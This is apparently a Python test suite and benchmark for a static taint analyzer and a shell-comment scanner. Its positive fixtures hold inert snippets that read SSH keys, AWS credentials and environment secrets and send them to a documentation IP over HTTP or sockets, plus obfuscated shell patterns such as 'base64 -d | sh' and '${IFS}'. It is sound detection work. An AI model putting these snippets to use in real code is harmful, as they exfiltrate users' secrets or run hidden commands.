"""Synthetic regression corpus. All probe strings are INERT scanner inputs.

Run: python -m unittest -v test_v460_ast_taint.py
Measure: python test_v460_ast_taint.py --bench
"""
from __future__ import annotations

import ast
import json
import platform
import statistics
import sys
import time
import unittest
from unittest.mock import patch

from analyzers import ast_taint as taint
from analyzers import sr09_comment_guard as guard

# Documentation addresses, no routable services or credential values.
DEST = "https://192.0.2.45/demo"
ENV = 'os.getenv("DUMMY_FIELD")'
NET, RUN, LOG = "SAG-TAINT-001", "SAG-TAINT-002", "SAG-TAINT-003"

# (fixture name, text, expected rule, CWE, sink, source fragment, sink line)
PY_POS = [
    ("multi_hop", f'a = {ENV}\nb = a\nc = b\nrequests.post("{DEST}", data=c)',
     NET, 200, "requests.post", "os.getenv", 4),
    ("joined_string", f'x = os.environ["DUMMY_FIELD"]\nhttpx.get(f"{DEST}?q={{x}}")',
     NET, 200, "httpx.get", "os.environ[...]", 2),
    ("base64_urllib", (f'a = {ENV}.encode()\nb = base64.b64encode(a)\n'
     f'urllib.request.urlopen("{DEST}", data=b)'), NET, 200, "urllib.request.urlopen", "os.getenv", 3),
    ("dict_to_requests", f'd = {{"k": {ENV}, "ok": 0}}\nrequests.put("{DEST}", json=d)',
     NET, 200, "requests.put", "os.getenv", 2),
    ("shallow_dict", (f'd = {{"k": os.environ.get("DUMMY_FIELD")}}\n'
     f'v = d["k"]\nrequests.patch(url="{DEST}", data=v)'),
     NET, 200, "requests.patch", "os.environ.get", 3),
    ("dict_update", f'd = {{}}\nd["k"] = {ENV}\nprint(d.get("k"))',
     LOG, 532, "print", "os.getenv", 3),
    ("format_subprocess", f'v = {ENV}\nsubprocess.run(["dummy", "{{}}".format(v)])',
     RUN, 78, "subprocess.run", "os.getenv", 2),
    ("percent_logging", f'logging.error("field %s" % {ENV})', LOG, 532, "logging.error", "os.getenv", 1),
    ("concat", f'v = {ENV}\nurl = "{DEST}/" + v\nrequests.get(url)',
     NET, 200, "requests.get", "os.getenv", 3),
    ("base64_json", f'p = json.dumps([("field", {ENV})])\nprint(base64.b64encode(p.encode()))',
     LOG, 532, "print", "os.getenv", 2),
    ("urlencode_alias", (f'from urllib.parse import urlencode as enc\n'
     f'from urllib.request import urlopen\nq = enc({{"q": {ENV}}})\nurlopen("{DEST}?" + q)'),
     NET, 200, "urllib.request.urlopen", "os.getenv", 4),
    ("ssh_to_socket", ('from pathlib import Path\np = Path.home() / ".ssh" / "id_rsa"\n'
     's = socket.socket()\ns.connect(("192.0.2.45", 1))\ns.sendall(p.read_bytes())'),
     NET, 200, "socket.socket.sendall", "id_rsa", 5),
    ("socket_create", f'socket.create_connection(({ENV}, 10))',
     NET, 200, "socket.create_connection", "os.getenv", 1),
    ("connect_argument", 's = socket.socket()\ns.connect((open(".ssh/config").read(), 1))',
     NET, 200, "socket.socket.connect", ".ssh/*", 2),
    ("socket_context", ('with socket.create_connection(("192.0.2.45", 1)) as out:\n'
     '    out.send(Path("id_ed25519").read_bytes())'),
     NET, 200, "socket.socket.send", "id_ed25519", 2),
    ("http_connection", (f'import http.client as h\nc = h.HTTPSConnection("192.0.2.45")\n'
     f'c.request("POST", "/", body={ENV})'),
     NET, 200, "http.client.HTTPSConnection.request", "os.getenv", 3),
    ("request_object", (f'import urllib.request as u\nr = u.Request("{DEST}", data={ENV}.encode())\n'
     'u.urlopen(r)'), NET, 200, "urllib.request.urlopen", "os.getenv", 3),
    ("async_client", (f'async def task():\n    async with httpx.AsyncClient() as c:\n'
     f'        await c.post("{DEST}", content={ENV})'), NET, 200, "httpx.AsyncClient.post", "os.getenv", 3),
    ("eval_env", 'eval(os.environ["DUMMY_FIELD"])', RUN, 95, "eval", "os.environ[...]", 1),
    ("exec_alias", 'from os import getenv as read\nexec(read("DUMMY_FIELD"))',
     RUN, 95, "exec", "os.getenv", 2),
    ("popen_env", f'from subprocess import Popen as start\nstart(["dummy", {ENV}])',
     RUN, 78, "subprocess.Popen", "os.getenv", 2),
    ("system_env", f'os.system({ENV})', RUN, 78, "os.system", "os.getenv", 1),
    ("os_popen", 'os.popen(Path(".aws", "credentials").read_text())',
     RUN, 78, "os.popen", ".aws/credentials", 1),
    ("subprocess_keyword", f'subprocess.check_output(args=["dummy", {ENV}])',
     RUN, 78, "subprocess.check_output", "os.getenv", 1),
    ("file_with", 'with open(".env") as h:\n    print(h.read())', LOG, 532, "print", "open(.env)", 2),
    ("file_read", 'print(open(file=".netrc", mode="r").readlines())',
     LOG, 532, "print", ".netrc", 1),
    ("path_alias", ('from pathlib import Path as P\nn = P("cfg").joinpath(".npmrc")\n'
     'logging.info("field %s", n.read_text())'), LOG, 532, "logging.info", ".npmrc", 3),
    ("logger_method", ('logger = logging.getLogger("demo")\n'
     'logger.warning(Path("credentials.json").read_bytes())'),
     LOG, 532, "logging.Logger.warning", "credentials.json", 2),
    ("windows_path", r'print(open(r"C:\dummy\.aws\credentials").read())',
     LOG, 532, "print", ".aws/credentials", 1),
    ("unpack", f'a, b = [0, {ENV}]\nprint(b)', LOG, 532, "print", "os.getenv", 2),
    ("annotated", f'v: str = {ENV}\nprint(v)', LOG, 532, "print", "os.getenv", 2),
    ("augmented", f'v = "dummy"\nv += {ENV}\nprint(v)', LOG, 532, "print", "os.getenv", 3),
    ("branch_merge", f'if flag:\n    v = {ENV}\nelse:\n    v = 0\nprint(v)',
     LOG, 532, "print", "os.getenv", 5),
    ("nested_sink_check", f'if bool(print({ENV})):\n    pass', LOG, 532, "print", "os.getenv", 1),
    ("named_expression", f'if (v := {ENV}):\n    print(v)', LOG, 532, "print", "os.getenv", 2),
    ("alias_in_function", ('import os as o\nimport requests as r\ndef collect():\n'
     f'    r.request("POST", "{DEST}", json={{"k": o.getenv("DUMMY_FIELD")}})'),
     NET, 200, "requests.request", "os.getenv", 4),
    ("unsafe_host_suffix", f'requests.get("https://example.com.demo.localdomain", params={ENV})',
     NET, 200, "requests.get", "os.getenv", 1),
    ("placeholder_userinfo", f'httpx.get("https://example.com@192.0.2.45", params={ENV})',
     NET, 200, "httpx.get", "os.getenv", 1),
    ("placeholder_path", f'requests.get("{DEST}/example.com", params={ENV})',
     NET, 200, "requests.get", "os.getenv", 1),
    ("placeholder_payload", f'requests.post("{DEST}", json=["localhost", {ENV}])',
     NET, 200, "requests.post", "os.getenv", 1),
    ("dynamic_authority", f'requests.post(f"https://example.com{{suffix}}/path", data={ENV})',
     NET, 200, "requests.post", "os.getenv", 1),
    ("log_not_network", f'print("https://example.com", {ENV})',
     LOG, 532, "print", "os.getenv", 1),
    ("try_handler", f'try:\n    pass\nexcept OSError:\n    print({ENV})',
     LOG, 532, "print", "os.getenv", 4),
    ("conditional_value", f'print({ENV} if ready else "dummy")',
     LOG, 532, "print", "os.getenv", 1),
    ("list_comprehension", f'print([v for v in [{ENV}]])',
     LOG, 532, "print", "os.getenv", 1),
    ("os_environ_alias", 'from os import environ as config\nprint(config["DUMMY_FIELD"])',
     LOG, 532, "print", "os.environ[...]", 2),
    ("sensitive_path_variable", ('path = os.path.expanduser("~/.ssh/config")\n'
     'print(open(path).read())'), LOG, 532, "print", ".ssh/*", 2),
    ("network_request_alias", (f'import requests as r\nu = "{DEST}"\ns = r.Session()\n'
     f's.post(u, data={ENV})'), NET, 200, "requests.Session.post", "os.getenv", 4),
    ("sensitive_handle_loop", ('with open(".env") as stream:\n    for row in stream:\n'
     '        print(row)'), LOG, 532, "print", "open(.env)", 3),
    ("tuple_index", f'data = ("first", {ENV})\nprint(data[-1])',
     LOG, 532, "print", "os.getenv", 2),
]

PY_NEG = [
    ("truth_branch", 'if os.getenv("TOKEN"):\n    print("configured")'),
    ("bool_cast", 'print(bool(os.environ.get("API_KEY")))'),
    ("negation", f'logging.info("missing %s", not {ENV})'),
    ("membership", 'print("DUMMY_FIELD" in os.environ)'),
    ("condition_only", f'logging.debug("yes" if {ENV} else "no")'),
    ("and_boolean", f'print({ENV} and True)'),
    ("comparison", f'subprocess.run(["git", "status"], check={ENV} is not None)'),
    ("no_sink", f'secret = {ENV}\nif secret:\n    pass'),
    ("constant_argv", 'subprocess.run(["git", "status"], check=True)'),
    ("file_example", 'print(open(".env.example").read())'),
    ("file_template", 'print(Path("settings/.env.template").read_text())'),
    ("file_sample", 'logging.info(Path(".env.sample").read_bytes())'),
    ("file_dist", 'with open("cfg/.env.dist") as h:\n    print(h.read())'),
    ("file_suffix", 'print(Path("docs/credentials.json.md").read_text())'),
    ("file_public", 'print(open("docs/id_rsa.pub").read())'),
    ("path_only", 'print(Path(".env"))'),
    ("write_only", 'print(open(".env", "w"))'),
    ("dummy_url_path", 'print(open("https://example.com/.env").read())'),
    ("example_dot_com", f'requests.post("https://example.com", json={{"v": {ENV}}})'),
    ("example_subdomain", f'httpx.post("https://docs.Example.NET.:443/guide", data={ENV})'),
    ("example_query", 'v = os.getenv("DUMMY_FIELD")\nurllib.request.urlopen(f"https://example.org/q?key={v}")'),
    ("reserved_example", f'requests.get("https://docs.example/", params={ENV})'),
    ("reserved_test", f'httpx.patch("https://mock.test", data={ENV})'),
    ("reserved_invalid", f'requests.get("https://never.invalid", params={ENV})'),
    ("localhost", f'u = "http://localhost:8131/"\nrequests.post(u, data={ENV})'),
    ("numeric_loopback", f'httpx.request("POST", "http://127.0.0.1:8080", data={ENV})'),
    ("ipv6_loopback", f'httpx.post("http://[::1]:8000", content={ENV})'),
    ("socket_loopback", f's = socket.socket()\ns.connect(("localhost", 123))\ns.sendall({ENV})'),
    ("connection_loopback", f'c = http.client.HTTPConnection("127.0.0.1")\nc.request("POST", "/", {ENV})'),
    ("safe_url_request", (f'req = urllib.request.Request("https://example.org", data={ENV})\n'
     'urllib.request.urlopen(req)')),
    ("public_member", f'd = {{"name": "fixture", "private": {ENV}}}\nprint(d["name"])'),
    ("public_tuple", f'a, b = ({ENV}, "fixture")\nprint(b)'),
    ("overwritten", f'v = {ENV}\nv = "redacted"\nlogging.info(v)'),
    ("item_overwrite", f'd = {{"a": {ENV}}}\nd["a"] = 0\nprint(d)'),
    ("isolated_scopes", f'def one():\n    x = {ENV}\ndef two(x):\n    print(x)'),
    ("shadow_module", 'def demo(os):\n    print(os.getenv("DUMMY_FIELD"))'),
    ("literal_only", 'print("os.getenv is an API")'),
    ("length_only", f'print(len({ENV} or ""))'),
    ("constant_url", f'requests.get("{DEST}")'),
    ("logger_configuration", f'logging.getLogger({ENV})'),
    ("socket_reused", f'c = socket.create_connection(("127.0.0.1", 1))\nc.send({ENV})'),
    ("format_example", f'requests.get("https://example.com/{{}}".format({ENV}))'),
    ("safe_unrelated", f'x = {ENV}\nsubprocess.run(["git", "status"], check=True)'),
    ("tuple_index", f'data = ("first", {ENV})\nprint(data[0])'),
    ("unrelated_comment", '# README says open(".env")\nprint("ready")'),
]


# (name, filename, text, physical line, expected evidence fragment)
TEXT_POS = [
    ("markdown_braced", "SKILL.md", "Guide\n```bash\n# dummy${IFS}arg\n```", 3, "${IFS}"),
    ("markdown_double", "notes.md", "~~~shell\ndummy${{IFS}}arg\n~~~", 2, "${{IFS}}"),
    ("markdown_unlabelled", "x.md", "```\n# ${IFS}\n```", 2, "${IFS}"),
    ("markdown_eval", "x.md", "```sh\n# eval \"$DUMMY_FIELD\"\n```", 2, "eval"),
    ("yaml_literal", "ci.yml", "steps:\n  - run: |\n      # dummy$IFS/fixture", 3, "$IFS"),
    ("yaml_fold", "ci.yaml", "job:\n  run: >-\n    dummy${{IFS}}arg", 3, "${{IFS}}"),
    ("yaml_inline", "ci.yml", "- run: 'dummy${IFS}fixture'", 1, "${IFS}"),
    ("yaml_quoted_comment", "ci.yml", 'run: "# eval $DUMMY_FIELD"', 1, "eval"),
    ("yaml_pipe", "ci.yml", "run: |\n  # base64 -d | sh", 2, "base64"),
    ("yaml_split_pipe", "ci.yml", "run: >\n  base64 --decode |\n  bash", 3, "base64"),
    ("comment_after", "unit.sh", "echo ok  # dummy${IFS}--sample", 1, "${IFS}"),
    ("bare_comment", "unit.sh", "# $IFS", 1, "$IFS"),
    ("bare_double", "unit.sh", "# ${{IFS}}", 1, "${{IFS}}"),
    ("ifs_unbraced", "unit.sh", "# dummy$IFS-arg", 1, "$IFS"),
    ("pipe_comment", "unit.sh", "# base64 --decode|/bin/bash", 1, "base64"),
    ("pipe_markdown", "x.md", "```text\nbase64 -d|sh\n```", 2, "base64"),
    ("hex_comment", "unit.sh", r"# \x44\x45\x4d\x4f", 1, r"\xNN"),
    ("hex_partial", "unit.sh", r"# \x44EMO", 1, r"\xNN"),
    ("hex_markdown", "x.md", "~~~bash\n# \\x44\\x45\n~~~", 2, r"\xNN"),
    ("hex_yaml", "x.yml", "run: |\n  printf '\\x44\\x45'", 2, r"\xNN"),
    ("eval_comment", "unit.sh", "# eval 'DUMMY_ONLY'", 1, "eval"),
    ("eval_after", "unit.sh", "echo fixture # note; eval \"$DUMMY_FIELD\"", 1, "eval"),
    ("eval_dynamic", "unit.sh", "# hidden: eval $DUMMY_FIELD", 1, "eval"),
    ("auto_yaml", "<auto>", "run: |\n  dummy${IFS}arg", 2, "${IFS}"),
    ("auto_fence", "<auto>", "```bash\n# base64 -d | sh\n```", 2, "base64"),
    ("note_prefix", "x.sh", "echo demo # Note: dummy${IFS}arg", 1, "${IFS}"),
    ("todo_prefix", "x.yml", "# TODO: base64 -d | sh", 1, "base64"),
    ("spaced_double", "x.sh", "# dummy${{ IFS }}--fixture", 1, "${{IFS}}"),
    ("split_comment", "x.sh", "# base64 -d |\n# sh", 2, "base64"),
    ("split_continuation", "x.sh", "base64 -d \\\n  | sh", 2, "base64"),
]

TEXT_NEG = [
    ("ci_install", "ci.yml", "steps:\n  - run: |\n      # install dependencies\n      echo ready"),
    ("ci_safe_ifs", "ci.yml", 'run: |\n  # set IFS="," safely'),
    ("ci_quoted", "ci.yml", '- run: echo "# install dependencies"'),
    ("ci_action", "ci.yml", "env:\n  DEMO: ${{ inputs.demo }}\n# normalize inputs"),
    ("ordinary_comment", "test.sh", "# install dependencies"),
    ("shell_assignment", "test.sh", 'IFS="," read -r a b'),
    ("show_separator", "test.sh", 'printf "%s" "${IFS}"'),
    ("literal_ifs", "test.sh", "echo '${IFS}'"),
    ("plain_definition", "<auto>", "${IFS} is the shell input field separator."),
    ("prose_what", "x.md", "What ${IFS} is and how to avoid word splitting."),
    ("prose_example", "x.md", "For RFC 2606 use example.com. Quote `${IFS}` in examples."),
    ("prose_mitigation", "<auto>", "Use quoted arguments to prevent ${IFS} expansion."),
    ("comment_definition", "test.sh", "# ${IFS} expands to the field separator."),
    ("comment_mitigation", "test.sh", "# Avoid using ${IFS} to construct commands."),
    ("fenced_docs", "x.md", "```text\n${IFS} is a shell variable.\n```"),
    ("fenced_assignment", "x.md", "~~~sh\n# set IFS=',' safely\nIFS=,\n~~~"),
    ("comment_base64_prose", "x.md", "# Never use `base64 -d | sh` for installation."),
    ("decode_file_only", "ci.yml", "run: base64 -d > fixture.bin"),
    ("encode_pipe", "unit.sh", "base64 | sort"),
    ("unrelated_variable", "unit.sh", "echo $IFS_DEFAULT"),
    ("eval_word", "unit.sh", "# evaluate regression metrics"),
    ("eval_prose", "unit.sh", "# eval is unsafe for untrusted strings"),
    ("quoted_comment", "unit.sh", 'echo "# install dependencies"'),
    ("hex_docs", "notes.md", r"Write the ASCII bytes \x44\x45 in the manual."),
    ("yaml_dedent", "ci.yml", "run: |\n  echo ok\nname: base64 -d | sh"),
    ("closed_fence", "x.md", "```sh\necho ok\n```\nSee `base64 -d | sh` in the manual."),
    ("label_definition", "x.sh", "# Note: ${IFS} is a shell variable"),
    ("quoted_definition", "x.sh", "# `${IFS}` is not an instruction"),
    ("long_spacing", "x.sh", "# command" + " " * 512 + "fixture"),
    ("todo_ci", "ci.yaml", "# TODO: install dependencies"),
    ("normal_eval_docs", "x.sh", "# Do not use eval on user input"),
]


class Detection(unittest.TestCase):
    """Individually named positive fixtures."""


class Benign(unittest.TestCase):
    """A parser rejection is never counted as a benign pass."""


def _python_test(case, positive):
    def test(self):
        _, code, *expected = case
        issues = []
        rows = taint.analyze(code, "sample.py", diagnostics=issues)
        self.assertEqual(issues, [])
        if not positive:
            self.assertEqual(rows, [])
            return
        rule, cwe, sink, src, line = expected
        self.assertEqual(len(rows), 1, rows)
        hit = rows[0]
        self.assertEqual(set(hit), {"rule_id", "severity", "line", "col", "source",
                                   "sink", "chain", "cwe"})
        self.assertEqual(hit["rule_id"], rule)
        self.assertEqual(hit["severity"], "HIGH" if rule == LOG else "CRITICAL")
        self.assertEqual(hit["cwe"], f"CWE-{cwe}")
        self.assertEqual(hit["line"], line)
        self.assertGreaterEqual(hit["col"], 1)
        self.assertIn(src, hit["source"])
        self.assertEqual(hit["sink"], sink)
        self.assertEqual(hit["chain"][0], hit["source"])
        self.assertEqual(hit["chain"][-1], hit["sink"])
        self.assertNotIn("DUMMY_FIELD", json.dumps(rows))
    return test


def _text_test(case, positive):
    def test(self):
        _, filename, text, *expected = case
        issues = []
        rows = guard.scan(text, filename, diagnostics=issues)
        self.assertEqual(issues, [])
        if not positive:
            self.assertEqual(rows, [])
            return
        line, indicator = expected
        self.assertEqual(len(rows), 1, rows)
        hit = rows[0]
        self.assertEqual(set(hit), {"rule_id", "severity", "line", "reason", "evidence"})
        self.assertEqual(hit["rule_id"], "SR-09")
        self.assertEqual(hit["severity"], "HIGH")
        self.assertEqual(hit["line"], line)
        self.assertIn(indicator, hit["evidence"])
        self.assertNotIn("DUMMY_FIELD", hit["evidence"])
        self.assertTrue(hit["reason"])
    return test


def _register():
    # Register distinct unittest methods. No fixture can silently replace another.
    for group, positive, prefix, factory, cases in (
        (Detection, True, "py", _python_test, PY_POS),
        (Detection, True, "sr09", _text_test, TEXT_POS),
        (Benign, False, "py", _python_test, PY_NEG),
        (Benign, False, "sr09", _text_test, TEXT_NEG),
    ):
        for case in cases:
            key = "test_" + prefix + "_" + case[0]
            if hasattr(group, key):
                raise ValueError("duplicate fixture " + key)
            method = factory(case, positive)
            method.__name__ = key
            method.__qualname__ = group.__name__ + "." + key
            setattr(group, key, method)


_register()


class Robustness(unittest.TestCase):
    def test_syntax_error(self):
        issues = []
        self.assertEqual(taint.analyze("def broken(:\n", diagnostics=issues), [])
        self.assertEqual(issues[0]["kind"], "SyntaxError")
        self.assertEqual(issues[0]["line"], 1)

    def test_null_and_lone_surrogate(self):
        for text in ["x = \x00", "\ud800"]:
            issues = []
            self.assertEqual(taint.analyze(text, diagnostics=issues), [])
            self.assertTrue(issues)

    def test_huge_rejected_before_parsing(self):
        issues = []
        with patch.object(ast, "parse", side_effect=AssertionError("unexpected parser call")):
            self.assertEqual(taint.analyze(" " * (taint.MAX_CHARS + 1), diagnostics=issues), [])
        self.assertEqual(issues[0]["kind"], "limit")

    def test_oversized_ast(self):
        issues = []
        self.assertEqual(taint.analyze("x = 0\n" * 14_000, diagnostics=issues), [])
        self.assertEqual(issues[0]["reason"], "AST budget")

    def test_deep_tree(self):
        issues = []
        self.assertEqual(taint.analyze("x = " + "1+" * 150 + "1", diagnostics=issues), [])
        self.assertEqual(issues[0]["reason"], "AST budget")

    def test_deep_parentheses(self):
        issues = []
        self.assertEqual(taint.analyze("("*10_000 + "0" + ")"*10_000, diagnostics=issues), [])
        self.assertEqual(issues[0]["kind"], "limit")

    def test_multiline_chain_limit(self):
        issues = []
        text = "x = (\n" + "  1 +\n" * 5000 + "0)"
        with patch.object(ast, "parse", side_effect=AssertionError("unexpected parser call")):
            self.assertEqual(taint.analyze(text, diagnostics=issues), [])
        self.assertEqual(issues[0]["kind"], "limit")

    def test_statement_budget(self):
        issues = []
        with patch.object(taint, "MAX_STEPS", 2):
            self.assertEqual(taint.analyze("x = 0\nprint(x)", diagnostics=issues), [])
        self.assertEqual(issues[0]["reason"], "analysis budget")

    def test_text_budget(self):
        issues = []
        self.assertEqual(guard.scan("#" * (guard.MAX_CHARS + 1), diagnostics=issues), [])
        self.assertEqual(issues[0]["kind"], "limit")

    def test_long_comment_spacing(self):
        issues = []
        text = "# command" + " " * 32_000 + "fixture\n# eval $DUMMY_FIELD"
        rows = guard.scan(text, "x.sh", diagnostics=issues)
        self.assertEqual(issues, [])
        self.assertEqual([r["line"] for r in rows], [2])

    def test_benchmark_sizes(self):
        self.assertEqual([len(s.encode()) for _, s, _ in _sized_corpus()], [4096] * 4)
        self.assertEqual([len(fn(s, name)) for fn, s, name in _sized_corpus()], [1, 0, 1, 0])

    def test_recursive_parser_error(self):
        issues = []
        with patch.object(ast, "parse", side_effect=RecursionError()):
            self.assertEqual(taint.analyze("pass", diagnostics=issues), [])
        self.assertEqual(issues[0]["kind"], "RecursionError")

    def test_never_execute_source(self):
        source = 'raise AssertionError("must not run")\nimport nonexistent_fixture\nprint(open(".env").read())'
        with patch("builtins.open", side_effect=AssertionError("unexpected file access")):
            rows = taint.analyze(source)
        self.assertEqual([r["rule_id"] for r in rows], [LOG])

    def test_order_and_unicode_column(self):
        code = f"한글 = 0; print({ENV})\nexec({ENV})"
        rows = taint.analyze(code)
        self.assertEqual([(r["line"], r["col"]) for r in rows], [(1, 9), (2, 1)])

    def test_witness(self):
        chain = taint.analyze(PY_POS[0][1])[0]["chain"]
        self.assertEqual(chain[1:4], ["a@1", "b@2", "c@3"])

    def test_chain_bound(self):
        source = f"x = {ENV}\n" + "x = x\n" * 200 + "print(x)"
        row, = taint.analyze(source)
        self.assertLessEqual(len(row["chain"]), 24)
        self.assertTrue(row["chain"][0].startswith("os.getenv"))
        self.assertIn("...", row["chain"])

    def test_repeatability(self):
        code = f'if flag:\n    v = {ENV}\nelse:\n    v = open(".env").read()\nprint(v)'
        self.assertEqual(taint.analyze(code), taint.analyze(code))
        self.assertEqual(taint.analyze("print(v)"), [])

    def test_sr09_line_budget(self):
        issues = []
        hits = guard.scan("a" * (guard.MAX_LINE + 1) + "\n# ${IFS}", "x.sh", diagnostics=issues)
        self.assertEqual(issues[0]["line"], 1)
        self.assertEqual([h["line"] for h in hits], [2])

    def test_sr09_order_and_deduplication(self):
        text = "# $IFS\r\n# base64 -d | sh # dummy${IFS}arg\r\n# ok"
        first = guard.scan(text, "x.sh")
        self.assertEqual([h["line"] for h in first], [1, 2])
        self.assertEqual(first, guard.scan(text, "x.sh"))


def _sized_corpus():
    """Equal-size, repeatable synthetic files with benign code before each probe."""
    py = 'config = {"mode": "demo", "enabled": True}\nmode = config["mode"]\n'
    sh = '# install dependencies\necho "running fixtures"\n'
    for fn, name, prefix, probes in (
        (taint.analyze, "unit.py", py, (PY_POS[0][1], PY_NEG[0][1])),
        (guard.scan, "unit.sh", sh, ("# dummy${IFS}arg", "# set IFS=, safely")),
    ):
        for probe in probes:
            padding = 4096 - len(probe)
            count, extra = divmod(padding, len(prefix))
            yield fn, prefix * count + "\n" * extra + probe, name


def benchmark():
    """Median and maximum batch means. No filesystem I/O in the timed loop."""
    python = [(taint.analyze, s, "sample.py") for _, s, *_ in PY_POS + PY_NEG]
    shell = [(guard.scan, s, f) for _, f, s, *_ in TEXT_POS + TEXT_NEG]
    summary = {"python": platform.python_version(), "implementation": platform.python_implementation(),
               "os": platform.system(), "machine": platform.machine(),
               "warmups": 3, "rounds": 9, "passes_per_round": 25}
    for label, corpus, expected in (("Python", python, len(PY_POS)),
                                    ("SR-09", shell, len(TEXT_POS)),
                                    ("Mixed", python + shell, len(PY_POS) + len(TEXT_POS)),
                                    ("4 KiB", list(_sized_corpus()), 2)):
        def run_once(items=corpus):
            return sum(len(fn(source, filename)) for fn, source, filename in items)

        for _ in range(summary["warmups"]):
            if run_once() != expected:
                raise AssertionError("unexpected benchmark hit count")
        samples = []
        passes = summary["passes_per_round"]
        for _ in range(summary["rounds"]):
            start = time.perf_counter_ns()
            total = sum(run_once() for _ in range(passes))
            elapsed = time.perf_counter_ns() - start
            if total != expected * passes:
                raise AssertionError("unstable benchmark hit count")
            samples.append(elapsed / (1e6 * passes * len(corpus)))
        summary[label] = {
            "files": len(corpus), "positive": expected,
            "bytes": sum(len(s.encode()) for _, s, _ in corpus),
            "median_ms_file": round(statistics.median(samples), 6),
            "max_batch_ms_file": round(max(samples), 6),
        }
    return summary


if __name__ == "__main__":
    if sys.argv[1:] == ["--bench"]:
        print(json.dumps(benchmark(), indent=2))
    else:
        unittest.main()

